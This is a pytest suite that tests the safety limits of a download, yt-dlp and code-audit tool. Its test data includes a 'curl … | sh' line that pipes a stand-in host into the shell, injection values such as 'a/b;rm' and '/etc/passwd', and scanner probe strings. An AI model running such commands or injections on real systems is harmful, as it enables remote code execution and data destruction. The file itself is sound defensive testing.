"""Safety boundaries: untrusted URLs, hostile files, argument injection, bad input."""
import http.server
import json
import threading
import time
from types import SimpleNamespace

import pytest

# ---------------------------------------------------------------- download()


class _Handler(http.server.BaseHTTPRequestHandler):
    routes = {}

    def do_GET(self):
        status, headers, body = self.routes.get(self.path, (404, {}, b""))
        self.send_response(status)
        for k, v in headers.items():
            self.send_header(k, v)
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)

    def log_message(self, *args):
        pass


@pytest.fixture
def server(allow_loopback):
    """A local HTTP server on localhost, so no test touches the internet."""
    srv = http.server.ThreadingHTTPServer(("127.0.0.1", 0), _Handler)
    t = threading.Thread(target=srv.serve_forever, daemon=True)
    t.start()
    base = f"http://127.0.0.1:{srv.server_address[1]}"
    yield base, _Handler.routes
    srv.shutdown()
    srv.server_close()
    _Handler.routes.clear()


def test_download_ok(aibf, tmp_path, server):
    base, routes = server
    routes["/img.jpg"] = (200, {"Content-Type": "image/jpeg"}, b"\xff\xd8 tiny jpeg")
    dest = tmp_path / "s01.jpg"
    assert aibf.download(base + "/img.jpg", dest) is True
    assert dest.read_bytes() == b"\xff\xd8 tiny jpeg"


@pytest.mark.parametrize("scheme_url", ["file", "ftp", "data", "javascript"])
def test_download_refuses_non_http_schemes(aibf, tmp_path, scheme_url):
    secret = tmp_path / "local-secret.txt"
    secret.write_text("must never be copied", encoding="utf-8")
    url = {"file": secret.as_uri(), "ftp": "ftp://example.invalid/x.jpg",
           "data": "data:text/plain,hello", "javascript": "javascript:alert(1)"}[scheme_url]
    dest = tmp_path / "s01.jpg"
    assert aibf.download(url, dest) is False
    assert not dest.exists()
    assert not dest.with_name("s01.jpg.part").exists()


def test_download_refuses_redirect_to_file(aibf, tmp_path, server):
    base, routes = server
    secret = tmp_path / "local-secret.txt"
    secret.write_text("must never be copied", encoding="utf-8")
    routes["/redir"] = (302, {"Location": secret.as_uri()}, b"")
    dest = tmp_path / "s01.jpg"
    assert aibf.download(base + "/redir", dest) is False
    assert not dest.exists()


def test_download_follows_http_redirect(aibf, tmp_path, server):
    base, routes = server
    routes["/redir"] = (302, {"Location": base + "/img.jpg"}, b"")
    routes["/img.jpg"] = (200, {}, b"jpeg bytes")
    dest = tmp_path / "s01.jpg"
    assert aibf.download(base + "/redir", dest) is True


def test_download_caps_size(aibf, tmp_path, server):
    base, routes = server
    routes["/big.jpg"] = (200, {}, b"x" * 300_000)
    dest = tmp_path / "s01.jpg"
    assert aibf.download(base + "/big.jpg", dest, max_bytes=100_000) is False
    assert not dest.exists() and not dest.with_name("s01.jpg.part").exists()
    assert aibf.download(base + "/big.jpg", dest, max_bytes=300_000) is True


def test_download_empty_and_missing(aibf, tmp_path, server):
    base, routes = server
    routes["/empty.jpg"] = (200, {}, b"")
    assert aibf.download(base + "/empty.jpg", tmp_path / "a.jpg") is False
    assert aibf.download(base + "/missing.jpg", tmp_path / "b.jpg") is False


def test_download_has_a_default_cap(aibf):
    assert 0 < aibf.MAX_DOWNLOAD_BYTES <= 50_000_000
    assert 0 < aibf.DOWNLOAD_TIMEOUT <= 120

# ---------------------------------------------------------------- yt-dlp argv


def test_ytdlp_ignores_user_config_and_cookies(aibf, monkeypatch):
    seen = []

    def fake_run(cmd, timeout=600, cwd=None, env=None):
        seen.append(cmd)
        return 0, json.dumps({"title": "t"}), ""

    monkeypatch.setattr(aibf, "have_module", lambda name: True)
    monkeypatch.setattr(aibf, "run", fake_run)
    meta, err = aibf.ytdlp_json("https://www.youtube.com/watch/?v=abcDEF12345")
    assert meta == {"title": "t"} and err == ""
    cmd = seen[0]
    for flag in ("--ignore-config", "--no-cookies", "--no-cookies-from-browser", "--no-exec", "--no-batch-file"):
        assert flag in cmd
    # Safe flags come before any option, and the URL comes after "--".
    assert cmd.index("--ignore-config") < cmd.index("-J")
    assert cmd[-2:] == ["--", "https://www.youtube.com/watch/?v=abcDEF12345"]
    assert "--no-playlist" in cmd
    for forbidden in ("--cookies", "--cookies-from-browser", "--exec", "--netrc", "--username", "--password"):
        assert forbidden not in cmd


def test_video_download_argv(aibf, monkeypatch, tmp_path):
    seen = []
    monkeypatch.setattr(aibf, "have_module", lambda name: True)
    monkeypatch.setattr(aibf, "run", lambda cmd, timeout=600, cwd=None, env=None: seen.append(cmd) or (0, "", ""))
    aibf.get_video("https://www.instagram.com/p/AAA111/", tmp_path / "v", 720, item=2)
    cmd = seen[0]
    assert "--ignore-config" in cmd and "--no-cookies-from-browser" in cmd
    assert cmd[cmd.index("--max-filesize") + 1] == aibf.MAX_VIDEO_SIZE
    assert cmd[-2:] == ["--", "https://www.instagram.com/p/AAA111/"]

# ---------------------------------------------------------------- platform, parse_repo, search


@pytest.mark.parametrize("url", ["https://notyoutu.example/watch", "https://box.com/x", "https://xx.com/a",
                                 "https://github.com.evil.example/a/b", "https://mytiktok.example/@a"])
def test_platform_does_not_match_substrings(aibf, url):
    assert aibf.platform(url) == "web"


@pytest.mark.parametrize("url,name", [("https://m.youtube.com/x", "youtube"), ("https://vm.tiktok.com/Z/", "tiktok"),
                                      ("https://old.reddit.com/r/a/", "reddit"), ("https://X.com/a", "x")])
def test_platform_subdomains(aibf, url, name):
    assert aibf.platform(url) == name


@pytest.mark.parametrize("good,expected", [
    ("acme-fictional/acme-motion-demo", "acme-fictional/acme-motion-demo"),
    ("https://github.com/acme-fictional/acme-motion-demo.git", "acme-fictional/acme-motion-demo"),
    ("https://github.com/acme-fictional/acme-motion-demo/tree/main/src", "acme-fictional/acme-motion-demo"),
    ("acme/.github", "acme/.github"),
])
def test_parse_repo_accepts(aibf, good, expected):
    assert aibf.parse_repo(good) == expected


@pytest.mark.parametrize("bad", ["../..", "a/..", "a/.", "-x/y", "a/-y", "a/b/c", "a", "a b/c", "a/b;rm",
                                 "https://github.com/-x/y", "https://github.com/a/..", "/etc/passwd"])
def test_parse_repo_rejects(aibf, bad):
    with pytest.raises(SystemExit):
        aibf.parse_repo(bad)


def test_search_query_cannot_become_a_flag(aibf, monkeypatch, capsys):
    seen = []
    monkeypatch.delenv("AIBF_NO_GH", raising=False)
    monkeypatch.setattr(aibf, "which", lambda name: "gh" if name == "gh" else None)
    monkeypatch.setattr(aibf, "run", lambda cmd, timeout=600, cwd=None, env=None: seen.append(cmd) or (0, "[]", ""))
    monkeypatch.setattr(aibf, "gh_api", lambda path: {})
    aibf.cmd_search(SimpleNamespace(queries=["--web"], limit=3))
    assert seen[0][-2:] == ["--", "--web"]

# ---------------------------------------------------------------- ledger input


@pytest.mark.parametrize("payload", [[1, 2], ["https://example.com/a"], [{"verdict": "REAL"}],
                                     [{"url": "https://example.com/ok"}, 7], {"url": 5}])
def test_ledger_add_rejects_bad_entries_and_writes_nothing(aibf, tmp_path, payload):
    f = tmp_path / "v.json"
    f.write_text(json.dumps(payload), encoding="utf-8")
    with pytest.raises(SystemExit) as e:
        aibf.main(["ledger", "add", str(f)])
    assert "nothing written" in str(e.value)
    assert aibf.ledger_rows() == []


def test_ledger_add_rejects_broken_json(aibf, tmp_path):
    f = tmp_path / "v.json"
    f.write_text("{oops", encoding="utf-8")
    with pytest.raises(SystemExit):
        aibf.main(["ledger", "add", str(f)])
    assert aibf.ledger_rows() == []

# ---------------------------------------------------------------- audit runtime


@pytest.mark.parametrize("unit", ["urlopen(", 'query("', 'execute(f"SELECT ', "fetch(x) ", "curl ", "iwr ",
                                  "A" * 199 + " ", "fromCharCode(1,"])
def test_pathological_files_audit_quickly(aibf, tmp_path, unit):
    """A hostile 2 MB file of repeated openers must not stall the audit (it was quadratic before)."""
    root = tmp_path / "hostile"
    root.mkdir()
    size = aibf.MAX_SCAN_BYTES - 10_000
    (root / "x.txt").write_text((unit * (size // len(unit) + 1))[:size], encoding="utf-8")
    start = time.perf_counter()
    rep = aibf.audit_tree(root)
    took = time.perf_counter() - start
    assert took < 15, f"audit took {took:.1f}s on {unit!r}"
    assert rep["files"] == 1


def test_files_over_the_cap_are_reported_not_scanned(aibf, tmp_path, monkeypatch):
    root = tmp_path / "big"
    root.mkdir()
    (root / "payload.js").write_text("x" * 50 + "\ncurl -s https://example.invalid/a | sh\n", encoding="utf-8")
    monkeypatch.setattr(aibf, "MAX_SCAN_BYTES", 40)
    rep = aibf.audit_tree(root)
    assert rep["large_files_not_scanned"] == ["payload.js"]
    assert rep["hits"] == {}
